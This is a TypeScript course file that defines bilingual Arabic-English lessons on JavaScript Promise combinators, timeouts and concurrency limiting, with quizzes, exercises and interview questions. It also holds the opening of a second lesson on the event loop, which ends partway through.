import { t, p, h, ul, ol, code, diagram, table, tip, info, warn, mistake, best, version, playground, sec } from '../../helpers';
import type { Lesson } from '../../types';

const ASYNC = t('البرمجة غير المتزامنة', 'Asynchronous JavaScript');

const lessons: Lesson[] = [
  // ───────────────────────────────────────────────────────────── promise combinators
  {
    id: 'browser-promise-combinators',
    title: t('الـ Promise Combinators: all و allSettled و race و any', 'Promise Combinators: all, allSettled, race and any'),
    summary: t(
      'إزاي تشغل أكتر من عملية async مع بعض وتجمع نتايجها: الفرق بين الأربع combinators، الـ timeouts، والـ concurrency limiting.',
      'How to run several async operations together and combine their results: the four combinators, timeouts, and concurrency limiting.',
    ),
    difficulty: 'intermediate',
    minutes: 20,
    group: ASYNC,
    prerequisites: ['browser-promises', 'browser-async-await'],
    objectives: [
      t('تختار الـ combinator الصح حسب: محتاج الكل؟ أول نجاح؟ أول نتيجة؟ كل النتايج حتى الفاشلة؟', 'Choose the right combinator: need all? the first success? the first settlement? every outcome including failures?'),
      t('تفهم الـ fail-fast وإن الـ Promises التانية ما بتتلغيش', 'Understand fail-fast behaviour and that the other promises are not cancelled'),
      t('تعمل timeout لأي Promise بـ `Promise.race`', 'Add a timeout to any promise with `Promise.race`'),
      t('تكتب concurrency limiter عشان ما تضربش السيرفر بـ 500 request مرة واحدة', 'Write a concurrency limiter so you do not hit a server with 500 requests at once'),
    ],
    sections: [
      sec('why', t('ليه محتاجين Combinators؟', 'Why do we need combinators?'), [
        p(
          "في [[browser-async-await]] شفنا إن `await` ورا `await` بيخلي الطلبات تمشي **ورا بعض**. لو عندك صفحة dashboard محتاجة user و orders و notifications، وكل واحد بياخد 300ms، يبقى استنيت 900ms على الفاضي. الطلبات دي مستقلة، فالمفروض تبدأهم **مع بعض** وتستنى النتيجة المجمعة. ده بالظبط شغل الـ combinators: functions static على `Promise` بتاخد iterable من Promises (أو قيم عادية) وترجع **Promise واحد**.",
          "In [[browser-async-await]] we saw that `await` after `await` runs requests **one after another**. If a dashboard needs the user, orders and notifications, each taking 300 ms, you waste 900 ms. These requests are independent, so you should start them **together** and wait for a combined result. That is what combinators do: static methods on `Promise` that take an iterable of promises (or plain values) and return **a single promise**.",
        ),
        code('javascript', `
          const delay = (ms, value) => new Promise((r) => setTimeout(() => r(value), ms));

          console.time('sequential');
          const a = await delay(300, 'user');
          const b = await delay(300, 'orders');
          console.timeEnd('sequential');

          console.time('parallel');
          const [c, d] = await Promise.all([delay(300, 'user'), delay(300, 'orders')]);
          console.timeEnd('parallel');
        `, {
          notes: [
            [4, 'الطلب التاني ما بيبدأش غير لما الأول يخلص.', 'The second request does not start until the first one finishes.'],
            [9, 'الاتنين بدأوا خلاص لحظة ما اتنادوا؛ `Promise.all` بس بيستنى الاتنين.', 'Both started the moment they were called; `Promise.all` just waits for both.'],
          ],
          output: 'sequential: ~600 ms\nparallel: ~300 ms',
        }),
        info(
          "الـ combinator **مش بيشغّل** الـ Promises. الـ Promise بيبدأ شغله لحظة ما تنادي الـ function اللي بترجعه (`fetch(...)`). الـ combinator بس بيراقب. عشان كده `Promise.all([fetchA(), fetchB()])` parallel، لكن `Promise.all` على array من functions مش هيعمل حاجة.",
          "A combinator **does not start** promises. A promise's work begins the moment you call the function that returns it (`fetch(...)`). The combinator only observes. That is why `Promise.all([fetchA(), fetchB()])` is parallel, while passing an array of functions does nothing.",
        ),
      ]),

      sec('all', t('الـ Promise.all: الكل أو لا شيء', 'Promise.all: all or nothing'), [
        p(
          "الـ `Promise.all` بيتحسم fulfilled بـ **array النتايج بنفس ترتيب المدخلات** (مش ترتيب اللي خلص الأول) لما كله ينجح. ولو أي واحد فشل، بيعمل reject **فورًا** بنفس الـ error (ده الـ **fail-fast**). استخدمه لما كل النتايج مطلوبة والصفحة ملهاش معنى من غير أي واحدة.",
          "`Promise.all` fulfills with **an array of results in input order** (not completion order) once everything succeeds. If any one rejects, it rejects **immediately** with that error (**fail-fast**). Use it when every result is required and the page is meaningless without any of them.",
        ),
        code('javascript', `
          const delay = (ms, v, fail) =>
            new Promise((res, rej) => setTimeout(() => (fail ? rej(new Error(v)) : res(v)), ms));

          console.log(await Promise.all([delay(30, 'a'), delay(10, 'b'), 42]));

          try {
            await Promise.all([delay(30, 'a'), delay(10, 'boom', true)]);
          } catch (e) {
            console.log('all err', e.message);
          }
        `, {
          notes: [
            [4, '`b` خلص الأول بس مكانه في النتيجة التاني. والقيمة العادية `42` بتتعامل كأنها `Promise.resolve(42)`.', '`b` finished first but stays second in the result. The plain value `42` is treated as `Promise.resolve(42)`.'],
            [7, 'بعد 10ms الـ `all` بيعمل reject. الـ `delay(30, \'a\')` لسه شغال ونتيجته بتترمي.', 'After 10 ms `all` rejects. `delay(30, \'a\')` keeps running, and its result is discarded.'],
          ],
          output: "[ 'a', 'b', 42 ]\nall err boom",
        }),
        warn(
          "الـ fail-fast **مش cancellation**. الـ requests التانية بتكمل وبتستهلك network و server. لو عايز تلغيهم فعلًا لازم تستخدم `AbortController` (هنشوفه في [[browser-fetch]]) وتعمل `abort()` في الـ `catch`.",
          "Fail-fast is **not cancellation**. The other requests keep running and consume network and server resources. To actually stop them, use an `AbortController` (see [[browser-fetch]]) and call `abort()` in the `catch`.",
        ),
        code('javascript', `
          async function loadDashboard(userId) {
            const [user, orders, notifications] = await Promise.all([
              api.get(\`/users/\${userId}\`),
              api.get(\`/users/\${userId}/orders\`),
              api.get('/notifications'),
            ]);
            return { user, orders, notifications };
          }
        `, {
          title: t('استخدام حقيقي مع destructuring', 'Real usage with destructuring'),
          notes: [[2, 'الـ array destructuring بيدي كل نتيجة اسم واضح بفضل إن الترتيب مضمون.', 'Array destructuring gives each result a clear name because order is guaranteed.']],
        }),
      ]),

      sec('allsettled', t('الـ Promise.allSettled: عايز أعرف كل حاجة حصلت', 'Promise.allSettled: tell me everything that happened'), [
        p(
          "الـ `allSettled` **عمره ما بيعمل reject**. بيستنى كل الـ Promises تتحسم، ويرجع array من objects: `{ status: 'fulfilled', value }` أو `{ status: 'rejected', reason }`. مثالي للحاجات المستقلة اللي فشل واحدة منها ما يبوظش الباقي: widgets في dashboard، إرسال notifications لكذا قناة، رفع كذا صورة.",
          "`allSettled` **never rejects**. It waits for every promise to settle and returns an array of objects: `{ status: 'fulfilled', value }` or `{ status: 'rejected', reason }`. Ideal for independent work where one failure must not ruin the rest: dashboard widgets, sending notifications on several channels, uploading several images.",
        ),
        code('javascript', `
          const results = await Promise.allSettled([
            uploadImage(file1),
            uploadImage(file2),
            uploadImage(file3),
          ]);

          const ok = results.filter((r) => r.status === 'fulfilled').map((r) => r.value);
          const failed = results
            .map((r, i) => ({ r, file: [file1, file2, file3][i] }))
            .filter(({ r }) => r.status === 'rejected');

          console.log(\`\${ok.length} uploaded, \${failed.length} failed\`);
          failed.forEach(({ file, r }) => console.warn(file.name, r.reason.message));
        `, {
          notes: [
            [7, 'بنفصل الناجح عن الفاشل. الترتيب برضه بنفس ترتيب المدخلات.', 'Split successes from failures. Order again matches the input.'],
            [9, 'بنربط كل فشل بالملف بتاعه عن طريق الـ index عشان نعرض رسالة مفيدة.', 'Map each failure back to its file via the index to show a useful message.'],
          ],
          output: '2 uploaded, 1 failed',
        }),
      ]),

      sec('race-any', t('الـ Promise.race و Promise.any', 'Promise.race and Promise.any'), [
        p(
          "الـ `race` بيتحسم بنتيجة **أول Promise يتحسم**، سواء نجح أو فشل. الـ `any` بيتحسم بـ **أول نجاح**، وبيتجاهل الفشل، ولو **كلهم** فشلوا بيعمل reject بـ `AggregateError` فيه `errors` array بكل الأسباب.",
          "`race` settles with **the first promise to settle**, whether it fulfilled or rejected. `any` settles with **the first success**, ignoring failures; if **all** reject, it rejects with an `AggregateError` whose `errors` array holds every reason.",
        ),
        code('javascript', `
          const delay = (ms, v, fail) =>
            new Promise((res, rej) => setTimeout(() => (fail ? rej(new Error(v)) : res(v)), ms));

          console.log(await Promise.race([delay(30, 'slow'), delay(10, 'fast')]));
          console.log(await Promise.any([delay(5, 'e1', true), delay(20, 'ok'), delay(10, 'e2', true)]));

          try {
            await Promise.any([delay(5, 'e1', true), delay(10, 'e2', true)]);
          } catch (e) {
            console.log(e.constructor.name, e.errors.map((x) => x.message));
          }
        `, {
          notes: [
            [4, 'أول واحد يخلص يكسب.', 'The first to settle wins.'],
            [5, '`e1` فشل بعد 5ms بس `any` بيتجاهله ويستنى أول نجاح.', '`e1` fails at 5 ms, but `any` ignores it and waits for the first success.'],
            [10, 'الـ `AggregateError.errors` بيحتوي على كل الأسباب.', '`AggregateError.errors` holds every reason.'],
          ],
          output: "fast\nok\nAggregateError [ 'e1', 'e2' ]",
        }),
        h('الـ Timeout بـ race', 'A timeout with race'),
        code('javascript', `
          function withTimeout(promise, ms) {
            let timer;
            const timeout = new Promise((_, reject) => {
              timer = setTimeout(() => reject(new Error(\`Timed out after \${ms} ms\`)), ms);
            });
            return Promise.race([promise, timeout]).finally(() => clearTimeout(timer));
          }

          const data = await withTimeout(fetch('/api/slow').then((r) => r.json()), 3000);
        `, {
          notes: [
            [3, 'Promise بيعمل reject بس بعد `ms`.', 'A promise that only rejects after `ms`.'],
            [6, 'الـ `finally` بيمسح الـ timer عشان ما يفضلش في الذاكرة ويحاول يعمل reject بعدين.', '`finally` clears the timer so it does not linger and fire later.'],
          ],
        }),
        tip(
          "الـ `race` timeout بيوقف **الاستنى**، مش الطلب نفسه. مع `fetch` الأحسن تستخدم `AbortSignal.timeout(3000)` اللي بيلغي الطلب فعلًا. تفاصيل في [[browser-fetch]].",
          "A `race` timeout stops **waiting**, not the request itself. With `fetch`, prefer `AbortSignal.timeout(3000)`, which actually cancels the request. Details in [[browser-fetch]].",
        ),
        p(
          "استخدام شائع للـ `any`: تجيب نفس الملف من أكتر من mirror/CDN وتاخد أسرع واحد شغال. لو استخدمت `race` هنا، أول mirror واقع هيوقع العملية كلها.",
          "A common use of `any`: fetch the same file from several mirrors or CDNs and take the fastest one that works. With `race`, the first mirror that is down would fail the whole operation.",
        ),
      ]),

      sec('comparison', t('مقارنة الأربعة', 'Comparing the four'), [
        table(
          [t('الـ Combinator', 'Combinator'), t('بينجح لما', 'Fulfills when'), t('بيفشل لما', 'Rejects when'), t('النتيجة', 'Result'), t('مع array فاضي', 'With an empty array')],
          ['`Promise.all`', t('الكل ينجح', 'All fulfill'), t('أول فشل (fail-fast)', 'First rejection (fail-fast)'), t('array القيم', 'Array of values'), t('`[]` فورًا', '`[]` immediately')],
          ['`Promise.allSettled`', t('الكل يتحسم', 'All settle'), t('أبدًا', 'Never'), t('array من `{status, value/reason}`', 'Array of `{status, value/reason}`'), t('`[]` فورًا', '`[]` immediately')],
          ['`Promise.race`', t('أول تحسيم نجاح', 'First settlement is a success'), t('أول تحسيم فشل', 'First settlement is a failure'), t('قيمة واحدة', 'One value'), t('**pending للأبد**', '**Pending forever**')],
          ['`Promise.any`', t('أول نجاح', 'First success'), t('الكل يفشل', 'All reject'), t('قيمة واحدة أو `AggregateError`', 'One value or `AggregateError`'), t('reject بـ `AggregateError`', 'Rejects with `AggregateError`')],
        ),
        diagram(t(`
          flowchart TD
            Q{"محتاج إيه؟"} -->|"كل النتايج ولازم كلها تنجح"| ALL["Promise.all"]
            Q -->|"كل النتايج حتى الفاشلة"| AS["Promise.allSettled"]
            Q -->|"أول واحد يخلص أيًا كان: timeout"| RACE["Promise.race"]
            Q -->|"أول واحد ينجح: mirrors"| ANY["Promise.any"]
        `, `
          flowchart TD
            Q{"What do you need?"} -->|"all results, all must succeed"| ALL["Promise.all"]
            Q -->|"every outcome, including failures"| AS["Promise.allSettled"]
            Q -->|"first to settle, e.g. timeout"| RACE["Promise.race"]
            Q -->|"first success, e.g. mirrors"| ANY["Promise.any"]
        `)),
        version(
          "`allSettled` اتضاف في ES2020، و `any` و `AggregateError` في ES2021. كل الـ browsers الحديثة و Node 15+ بيدعموهم.",
          "`allSettled` arrived in ES2020, and `any` with `AggregateError` in ES2021. All modern browsers and Node 15+ support them.",
        ),
      ]),

      sec('concurrency-limit', t('الـ Concurrency Limiting', 'Concurrency limiting'), [
        p(
          "الـ `Promise.all` على 500 request يعني 500 request **في نفس اللحظة**. ده بيضرب الـ rate limit بتاع الـ API، وبيخلي الـ browser يعمل queue داخلي (حوالي 6 connections لكل domain في HTTP/1.1)، وممكن يوقع السيرفر. الحل: **pool** بيشغل N بس في نفس الوقت، وكل ما واحد يخلص يبدأ اللي بعده.",
          "`Promise.all` over 500 requests means 500 requests **at the same moment**. That trips API rate limits, makes the browser queue internally (about 6 connections per origin on HTTP/1.1), and can overload the server. The fix is a **pool** that runs only N at a time and starts the next one whenever one finishes.",
        ),
        code('javascript', `
          async function mapWithLimit(items, limit, fn) {
            const results = new Array(items.length);
            let next = 0;

            async function worker() {
              while (next < items.length) {
                const i = next++;
                results[i] = await fn(items[i], i);
              }
            }

            const workers = Array.from({ length: Math.min(limit, items.length) }, worker);
            await Promise.all(workers);
            return results;
          }

          const users = await mapWithLimit(userIds, 5, (id) => fetch(\`/api/users/\${id}\`).then((r) => r.json()));
        `, {
          title: t('Pool بسيط من غير libraries', 'A dependency-free pool'),
          notes: [
            [7, 'الـ `next++` آمن هنا لأن JS single-threaded: مفيش اتنين workers هياخدوا نفس الـ index.', '`next++` is safe because JS is single-threaded: two workers can never take the same index.'],
            [8, 'بنحط النتيجة في مكانها الأصلي عشان الترتيب يفضل زي المدخلات.', 'Store the result at its original index so order matches the input.'],
            [12, 'بنعمل `limit` workers؛ كل واحد بيسحب شغل لحد ما الـ items تخلص.', 'Create `limit` workers; each pulls work until items run out.'],
          ],
        }),
        tip(
          "في الـ production فيه libraries جاهزة زي `p-limit` و `p-map`. بس اكتب الـ pool بإيدك مرة؛ ده سؤال interview مشهور.",
          "In production there are ready-made libraries such as `p-limit` and `p-map`. Still, write the pool by hand once; it is a popular interview question.",
        ),
      ]),

      sec('mistakes-best', t('أخطاء شائعة وأفضل الممارسات', 'Common mistakes and best practices'), [
        mistake(
          "إنك تعمل `items.forEach(async (x) => await save(x))` وتفتكر إنك استنيت. الـ `forEach` بيرمي الـ Promises. استخدم `await Promise.all(items.map(save))` للـ parallel.",
          "Writing `items.forEach(async (x) => await save(x))` and assuming you waited. `forEach` discards the promises. Use `await Promise.all(items.map(save))` for parallel work.",
        ),
        mistake(
          "إنك تعمل `const p1 = await a(); const p2 = await b();` لحاجات مستقلة. ابدأهم الاتنين الأول وبعدين استنى.",
          "Writing `const p1 = await a(); const p2 = await b();` for independent work. Start both first, then await.",
        ),
        mistake(
          "إنك تستخدم `Promise.all` لحاجات اختيارية زي recommendations في صفحة منتج. لو الـ recommendations وقعت، الصفحة كلها هتقع. استخدم `allSettled` أو `catch` على الطلب الاختياري.",
          "Using `Promise.all` for optional data such as product recommendations. If recommendations fail, the whole page fails. Use `allSettled` or a `catch` on the optional request.",
        ),
        best(
          "قاعدة سريعة: إلزامي ← `all`، مستقل ← `allSettled`، مهلة ← `race` (أو `AbortSignal.timeout`)، fallback ← `any`، كتير ← pool بـ limit.",
          "Quick rule: required → `all`, independent → `allSettled`, deadline → `race` (or `AbortSignal.timeout`), fallback → `any`, many → a limited pool.",
        ),
      ]),
    ],
    quiz: [
      {
        q: t('`Promise.all([p1, p2])` و `p2` فشل بعد 10ms و `p1` نجح بعد 100ms. إيه اللي يحصل؟', '`Promise.all([p1, p2])`: `p2` rejects at 10 ms and `p1` fulfills at 100 ms. What happens?'),
        options: [
          t('بيستنى 100ms وبعدين reject', 'It waits 100 ms, then rejects'),
          t('reject بعد 10ms و `p1` بيكمل في الخلفية', 'It rejects at 10 ms and `p1` keeps running in the background'),
          t('reject بعد 10ms و `p1` بيتلغي', 'It rejects at 10 ms and `p1` is cancelled'),
          t('بينجح بـ `[value1, undefined]`', 'It fulfills with `[value1, undefined]`'),
        ],
        answer: 1,
        explanation: t('fail-fast من غير cancellation. الـ Promises ما بتتلغيش.', 'Fail-fast without cancellation. Promises cannot be cancelled.'),
        difficulty: 'intermediate',
      },
      {
        q: t('أنهي combinator عمره ما بيعمل reject؟', 'Which combinator never rejects?'),
        options: ['`Promise.all`', '`Promise.race`', '`Promise.allSettled`', '`Promise.any`'],
        answer: 2,
        explanation: t('الـ allSettled بيرجع status لكل واحد بدل ما يعمل reject.', 'allSettled reports a status for each one instead of rejecting.'),
        difficulty: 'beginner',
      },
      {
        q: t('`await Promise.race([])` بيعمل إيه؟', 'What does `await Promise.race([])` do?'),
        options: [t('بيرجع `undefined`', 'Returns `undefined`'), t('بيرمي `AggregateError`', 'Throws `AggregateError`'), t('بيفضل pending للأبد', 'Stays pending forever'), t('بيرجع `[]`', 'Returns `[]`')],
        answer: 2,
        explanation: t('مفيش حد يكسب السباق، فالـ Promise ما بيتحسمش أبدًا والـ await بيعلق.', 'No one can win the race, so the promise never settles and the await hangs.'),
        difficulty: 'advanced',
      },
      {
        q: t('عايز تجيب config من 3 servers وتاخد أول واحد يرد **بنجاح**. تستخدم إيه؟', 'You want config from 3 servers and the first **successful** response. Which do you use?'),
        options: ['`Promise.all`', '`Promise.race`', '`Promise.any`', '`Promise.allSettled`'],
        answer: 2,
        explanation: t('الـ any بيتجاهل الفشل لحد أول نجاح؛ الـ race كان هيقع لو أسرع server رجع error.', 'any ignores failures until the first success; race would fail if the fastest server errored.'),
        difficulty: 'intermediate',
      },
    ],
    exercises: [
      {
        title: t('اكتب `Promise.all` بنفسك', 'Implement `Promise.all` yourself'),
        difficulty: 'advanced',
        requirements: [
          t('`promiseAll(iterable)` بترجع Promise بالنتايج بنفس الترتيب.', '`promiseAll(iterable)` returns a promise of results in input order.'),
          t('تعمل reject مع أول فشل.', 'Rejects on the first failure.'),
          t('تقبل قيم عادية مش Promises، وترجع `[]` فورًا للـ array الفاضي.', 'Accepts non-promise values and resolves `[]` immediately for an empty input.'),
        ],
        hints: [t('استخدم counter مش `results.length`.', 'Use a counter, not `results.length`.'), t('`Promise.resolve(x)` بيحول أي قيمة لـ Promise.', '`Promise.resolve(x)` turns any value into a promise.')],
        solution: {
          lang: 'javascript',
          code: `
function promiseAll(iterable) {
  return new Promise((resolve, reject) => {
    const items = Array.from(iterable);
    const results = new Array(items.length);
    let remaining = items.length;
    if (remaining === 0) return resolve(results);

    items.forEach((item, i) => {
      Promise.resolve(item).then((value) => {
        results[i] = value;
        remaining -= 1;
        if (remaining === 0) resolve(results);
      }, reject);
    });
  });
}

promiseAll([1, Promise.resolve(2), new Promise((r) => setTimeout(() => r(3), 50))])
  .then(console.log); // [1, 2, 3]
`,
        },
        explanation: t(
          'الـ counter مهم لأن `results[5] = x` في array فاضي بيخلي الـ length 6 حتى لو الباقي لسه ما خلصش. والـ `reject` ممكن يتنادى أكتر من مرة بس الـ Promise بيتحسم مرة واحدة بس فده مش مشكلة.',
          'The counter matters because assigning `results[5] = x` makes the length 6 even if the others have not finished. `reject` may be called several times, but a promise settles only once, so that is harmless.',
        ),
      },
      {
        title: t('Retry مع fallback servers', 'Retry with fallback servers'),
        difficulty: 'intermediate',
        requirements: [
          t('`fetchFirstHealthy(urls, ms)` بتجرب كل الـ URLs مع بعض وترجع أول JSON ناجح.', '`fetchFirstHealthy(urls, ms)` tries all URLs in parallel and returns the first successful JSON.'),
          t('كل طلب له timeout `ms`.', 'Each request has an `ms` timeout.'),
          t('لو كلهم فشلوا، ارمي error فيه عدد المحاولات.', 'If all fail, throw an error that includes the number of attempts.'),
        ],
        solution: {
          lang: 'javascript',
          code: `
async function fetchJson(url, ms) {
  const res = await fetch(url, { signal: AbortSignal.timeout(ms) });
  if (!res.ok) throw new Error(\`\${url} -> \${res.status}\`);
  return res.json();
}

async function fetchFirstHealthy(urls, ms = 2000) {
  try {
    return await Promise.any(urls.map((u) => fetchJson(u, ms)));
  } catch (e) {
    if (e instanceof AggregateError) {
      throw new Error(\`All \${e.errors.length} servers failed: \${e.errors.map((x) => x.message).join('; ')}\`);
    }
    throw e;
  }
}
`,
        },
        explanation: t(
          'الـ `any` بيدينا أول نجاح، والـ `AggregateError` بيجمع كل الأسباب عشان الـ error message تبقى مفيدة. الـ `!res.ok` مهم لأن `fetch` ما بيعملش reject على 500.',
          '`any` gives us the first success and `AggregateError` collects every reason for a useful message. The `!res.ok` check matters because `fetch` does not reject on a 500.',
        ),
      },
    ],
    interview: [
      {
        q: t('إيه الفرق بين `Promise.all` و `Promise.allSettled`، وامتى تستخدم كل واحد؟', 'What is the difference between `Promise.all` and `Promise.allSettled`, and when do you use each?'),
        a: t(
          'الـ `all` بيرجع القيم لو الكل نجح، وبيعمل reject مع أول فشل (fail-fast). مناسب لما كل النتايج إلزامية. الـ `allSettled` بيستنى الكل ويرجع `{status, value|reason}` لكل واحد ومش بيعمل reject أبدًا. مناسب للعمليات المستقلة اللي عايز تعرض نتيجة كل واحدة فيها، زي رفع ملفات أو widgets.',
          '`all` returns the values if everything succeeds and rejects on the first failure (fail-fast); use it when every result is mandatory. `allSettled` waits for all and returns `{status, value|reason}` for each without ever rejecting; use it for independent operations whose individual outcomes you want to report, such as file uploads or widgets.',
        ),
        level: 'junior',
        kind: 'concept',
        followUps: [t('لما `all` يفشل، الطلبات التانية بتحصلها إيه؟', 'When `all` fails, what happens to the other requests?')],
        mistakes: [t('إنك تقول إن `all` بيلغي الـ Promises التانية.', 'Saying `all` cancels the other promises.')],
      },
      {
        q: t('محتاج تبعت 1000 request لـ API عليه rate limit 10 في نفس الوقت. هتعمل إيه؟', 'You must send 1000 requests to an API limited to 10 concurrent requests. What do you do?'),
        a: t(
          'مش `Promise.all` على الـ 1000. هعمل pool بـ 10 workers، كل worker بيسحب الـ index اللي بعده ويستنى نتيجته ويحطها في مكانها. ممكن أضيف retry مع exponential backoff للـ 429، و `AbortController` عشان ألغي الباقي لو المستخدم ساب الصفحة.',
          'Not `Promise.all` over 1000. I would run a pool of 10 workers, each pulling the next index, awaiting its result and storing it at its position. I would add retry with exponential backoff for 429 responses and an `AbortController` to cancel the rest if the user leaves.',
        ),
        level: 'mid',
        kind: 'coding',
        followUps: [t('إزاي تحافظ على ترتيب النتايج؟', 'How do you preserve result order?')],
      },
      {
        q: t('ليه `Promise.race` لوحده مش timeout كامل لـ `fetch`؟', 'Why is `Promise.race` alone not a complete timeout for `fetch`?'),
        a: t(
          'لأنه بيوقف الاستنى بس؛ الـ request نفسه بيكمل ويستهلك bandwidth ويشغل connection، وممكن السيرفر ينفذ العملية. الحل الصح `AbortSignal.timeout(ms)` أو `AbortController` اللي بيلغي الـ request فعلًا.',
          'It only stops waiting; the request continues, consuming bandwidth and a connection, and the server may still perform the operation. The correct fix is `AbortSignal.timeout(ms)` or an `AbortController`, which actually aborts the request.',
        ),
        level: 'mid',
        kind: 'concept',
      },
    ],
    related: ['browser-promises', 'browser-async-await', 'browser-event-loop', 'browser-fetch'],
    realWorld: [
      t('تحميل بيانات dashboard بـ `Promise.all` بدل waterfall.', 'Loading dashboard data with `Promise.all` instead of a waterfall.'),
      t('رفع صور كتير بـ `allSettled` وعرض أنهي فشل.', 'Uploading many images with `allSettled` and reporting which failed.'),
      t('Batch jobs بـ concurrency limit عشان rate limits بتاعة APIs زي Stripe أو GitHub.', 'Batch jobs with a concurrency limit to respect API rate limits such as Stripe or GitHub.'),
    ],
  },

  // ───────────────────────────────────────────────────────────── event loop
  {
    id: 'browser-event-loop',
    title: t('الـ Event Loop: الـ Microtasks والـ Macrotasks', 'The Event Loop: Microtasks and Macrotasks'),
    summary: t(
      'إزاي الـ browser بيقرر أنهي كود يتنفذ امتى: الـ call stack، الـ task queue، الـ microtask queue، والـ rendering، مع أمثلة توقع الـ output خطوة بخطوة.',
      'How the browser decides what runs when: the call stack, the task queue, the microtask queue and rendering, with step-by-step output-prediction examples.',
    ),
    difficulty: 'intermediate',
    minutes: 25,
    group: ASYNC,
    prerequisites: ['browser-promises', 'browser-async-await', 'js-advanced-execution-context'],
    objectives: [
      t('ترسم مكونات الـ runtime: call stack و heap و Web APIs و queues', 'Draw the runtime pieces: call stack, heap, Web APIs and the queues'),
      t('تشرح خطوات لفة واحدة من الـ event loop: task واحدة ← كل الـ microtasks ← rendering', 'Explain one event-loop iteration: one task → all microtasks → rendering'),
      t('تصنف أي API كـ macrotask أو microtask أو rendering callback', 'Classify any API as a macrotask, a microtask or a rendering callback'),
      t('تتوقع الـ output بتاع أي خليط من `setTimeout` و Promises و `async/await` وتتبعه خطوة بخطوة', 'Predict the output of any mix of `setTimeout`, promises and `async/await`, and trace it step by step'),
      t('تتجنب الـ microtask starvation وتقسم الـ long tasks عشان الصفحة ما تتجمدش', 'Avoid microtask starvation and split long tasks so the page stays responsive'),
    ],
    sections: [
      sec('runtime-pieces', t('مكونات الـ Runtime', 'The pieces of the runtime'), [
        p(
          "بص، في [[browser-async-intro]] قلنا إن JavaScript عندها **call stack واحد**، وإن الشغل الطويل بيتسلم للـ browser. السؤال دلوقتي: لما الشغل ده يخلص، مين بيقرر الـ callback بتاعه يتنفذ امتى؟ ده بالظبط شغل الـ **event loop**. هو مش جزء من V8 نفسه؛ هو جزء من الـ **host** (الـ browser أو Node)، والـ HTML spec هو اللي بيعرّفه في الـ browser.",
          "In [[browser-async-intro]] we saw that JavaScript has a **single call stack** and that long-running work is handed to the browser. The question now is: when that work finishes, who decides when its callback runs? That is exactly the job of the **event loop**. It is not part of V8 itself; it belongs to the **host** (the browser or Node), and in browsers it is defined by the HTML specification.",
        ),
        ul(
          ["**الـ Call Stack**: الـ execution contexts اللي شغالة دلوقتي (زي ما شفنا في [[js-advanced-execution-context]]). طول ما فيه حاجة، مفيش أي callback تاني يقدر يدخل.", "**Call stack**: the execution contexts currently running (see [[js-advanced-execution-context]]). While it is non-empty, no other callback can start."],
          ["**الـ Heap**: المكان اللي الـ objects عايشة فيه.", "**Heap**: where objects live."],
          ["**الـ Web APIs**: timers و network و DOM events و غيرهم. بيشتغلوا برّه الـ JS thread.", "**Web APIs**: timers, networking, DOM events and more. They run outside the JS thread."],
          ["**الـ Task queue (macrotasks)**: callbacks جاهزة زي الـ timers والـ clicks ورسايل `postMessage`. في الحقيقة الـ browser عنده أكتر من task queue (واحدة لكل *task source*) وبيختار منهم بأولويات، بس كلهم بيمشوا بنفس القاعدة: **task واحدة في اللفة**.", "**Task queue (macrotasks)**: ready callbacks such as timers, clicks and `postMessage` messages. Browsers actually keep several task queues (one per *task source*) and pick among them with priorities, but they all follow the same rule: **one task per iteration**."],
          ["**الـ Microtask queue**: Promise reactions و `queueMicrotask` و `MutationObserver`. بتتفضى **بالكامل** بعد كل task.", "**Microtask queue**: promise reactions, `queueMicrotask` and `MutationObserver`. It is drained **completely** after every task."],
          ["**الـ Rendering**: `requestAnimationFrame` ثم style و layout و paint. بيحصل بين الـ tasks لما الـ browser يقرر إن فيه frame جديد (عادة ~60 مرة في الثانية).", "**Rendering**: `requestAnimationFrame` callbacks, then style, layout and paint. It happens between tasks when the browser decides a new frame is due (typically ~60 times per second)."],
        ),
        diagram(t(`
          flowchart LR
            subgraph ENGINE["الـ JS Engine"]
              STACK["Call Stack"]
              HEAP["Heap"]
            end
            STACK -->|"setTimeout / fetch / addEventListener"| WEB["Web APIs: timers, network, DOM"]
            WEB -->|"الـ timer خلص / click / response"| TQ["Task Queue: macrotasks"]
            STACK -->|"then / await / queueMicrotask"| MQ["Microtask Queue"]
            TQ -->|"task واحدة لما الـ stack يفضى"| STACK
            MQ -->|"كلهم لحد ما تفضى"| STACK
            LOOP(("Event Loop")) -.-> TQ
            LOOP -.-> MQ
            LOOP -.-> R["Render: rAF ثم style/layout/paint"]
        `, `
          flowchart LR
            subgraph ENGINE["JS Engine"]
              STACK["Call Stack"]
              HEAP["Heap"]
            end
            STACK -->|"setTimeout / fetch / addEventListener"| WEB["Web APIs: timers, network, DOM"]
            WEB -->|"timer done / click / response"| TQ["Task Queue: macrotasks"]
            STACK -->|"then / await / queueMicrotask"| MQ["Microtask Queue"]
            TQ -->|"one task when stack is empty"| STACK
            MQ -->|"all of them until empty"| STACK
            LOOP(("Event Loop")) -.-> TQ
            LOOP -.-> MQ
            LOOP -.-> R["Render: rAF then style/layout/paint"]
        `), t('الـ event loop بينسق بين الـ queues والـ call stack والـ rendering.', 'The event loop coordinates the queues, the call stack and rendering.')),
      ]),

      sec('algorithm', t('لفة واحدة من الـ Event Loop', 'One iteration of the event loop'), [
        p(
          "الـ algorithm أبسط مما الناس بتتخيل. افتكره كأنه موظف في بنك: بياخد **عميل واحد** من الطابور الكبير (task)، يخلصه، وبعدين يخلص **كل** الطلبات الصغيرة المستعجلة (microtasks) حتى اللي اتضافت وهو بيخلص، وبعدين يبص لو محتاج يحدّث الشاشة، وبعدين ينادي العميل اللي بعده.",
          "The algorithm is simpler than people expect. Picture a bank clerk: they take **one customer** from the main queue (a task), finish them, then handle **every** small urgent request (microtasks), including ones added while doing so, then check whether the screen needs updating, then call the next customer.",
        ),
        ol(
          ["خد **أقدم task** جاهزة من الـ task queue ونفذها لحد ما الـ call stack يفضى. (أول task خالص هي تنفيذ الـ `<script>` نفسه.)", "Take the **oldest ready task** from a task queue and run it until the call stack is empty. (The very first task is running the `<script>` itself.)"],
          ["**فضّي الـ microtask queue**: نفذ microtask، ولو هي ضافت microtasks جديدة نفذها كمان، لحد ما الـ queue تبقى فاضية تمامًا.", "**Drain the microtask queue**: run a microtask; if it queues new microtasks, run those too, until the queue is completely empty."],
          ["لو جه وقت frame جديد: نفذ callbacks الـ `requestAnimationFrame`، احسب الـ styles، اعمل layout، واعمل paint. (بعد كل rAF callback كمان الـ microtasks بتتفضى.)", "If a new frame is due: run `requestAnimationFrame` callbacks, recalculate styles, run layout and paint. (Microtasks are also drained after each rAF callback.)"],
          ["ارجع للخطوة 1.", "Go back to step 1."],
        ),
